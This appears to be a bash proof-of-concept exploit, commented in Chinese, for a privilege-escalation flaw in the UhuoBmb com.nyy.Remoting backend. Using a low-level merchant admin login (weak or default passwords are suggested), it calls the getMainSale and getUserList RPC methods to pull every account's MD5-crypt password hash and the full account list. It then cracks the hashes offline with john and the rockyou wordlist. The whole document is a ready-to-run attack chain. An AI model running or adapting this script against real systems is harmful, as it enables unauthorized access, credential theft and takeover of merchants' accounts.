#!/usr/bin/env bash
# UhuoBmb com.nyy.Remoting 后台 RPC 越权泄露账号口令哈希（getMainSale / getUserList）
# 前置: 任意 dpa 商户管理员会话（弱口令或已有凭据均可）
# 用法: bash uhuobmb_getmainsale_upass_leak.sh <源站IP或域名> <登录域名Host> [用户名] [密码]
#   例: bash uhuobmb_getmainsale_upass_leak.sh 127.0.0.1 shop.example.com admin <REDACTED>
set -u

SRC="${1:?need source ip/domain}"
HOSTHDR="${2:?need vhost Host header}"
U="${3:-admin}"
P="${4:-<REDACTED>}"
B="http://${SRC}"
JAR="$(mktemp)"; trap 'rm -f "$JAR"' EXIT

req() { # $1=path $2=body
  curl -s -b "$JAR" -c "$JAR" -X POST "${B}$1" \
    -H "Host: ${HOSTHDR}" \
    -H "Content-Type: application/json;charset=UTF-8" \
    -H "X-Requested-With: XMLHttpRequest" \
    --data-binary "$2"
}

echo "[*] 0) 预热会话 GET /UhuoBmb/bmb_login.jsp"
curl -s -o /dev/null -w "    http=%{http_code} size=%{size_download}\n" \
  -c "$JAR" "${B}/UhuoBmb/bmb_login.jsp" -H "Host: ${HOSTHDR}"

echo "[*] 1) 登录 BmbLoginManager.checkUser ${U}/***"
r=$(req "/UhuoBmb/Manager" "{\"para\":{\"user\":\"${U}\",\"password\":\"${P}\"},\"beanName\":\"BmbLoginManager\",\"method\":\"checkUser\"}")
echo "    $r"
echo "$r" | grep -q '"Status":true' || { echo "[-] 未取得会话，终止（检查口令/是否需要 X-Requested-With）"; exit 1; }

# 这里只需 dpa 级会话，不需要销售权限之外的额外授权
echo "[*] 2) SaleManager.getMainSale  —— 销售统计接口顺带回传 nameLst 用户整行（含 upass）"
req "/UhuoBmb/Manager" '{"para":{"odaystart":"20260101","odayend":"20261231","pagesize":"5","currentpage":"1"},"beanName":"SaleManager","method":"getMainSale"}' | tee /tmp/sale_full.json
echo

echo "[*] 3) 抽出口令哈希（\$1\$ = MD5-crypt）"
grep -oE '"upass":"[^"]+"' /tmp/sale_full.json | sed 's/.*:"//; s/"$//' | sort -u | tee upass.txt
echo "    共 $(wc -l < upass.txt) 条唯一哈希"

echo "[*] 4) UserShopManager.getUserList —— 一次返回全商户账号清单"
req "/UhuoBmb/Manager" '{"para":{"ucodeoruname":""},"beanName":"UserShopManager","method":"getUserList"}' | tee /tmp/userlist.json
echo

echo "[*] 5) 统计账号数与角色分布"
grep -oE '"roleid":"[a-z]+"' /tmp/userlist.json | sort | uniq -c

echo "[*] 6) 离线爆破（可选，需 john）"
if [ -s upass.txt ] && command -v john >/dev/null 2>&1; then
  john --format=md5crypt upass.txt --wordlist=/usr/share/wordlists/rockyou.txt 2>&1 | tail -5
  john --format=md5crypt --show upass.txt
else
  echo "    john 不存在或未取到哈希，跳过：john --format=md5crypt upass.txt --wordlist=<dict>"
fi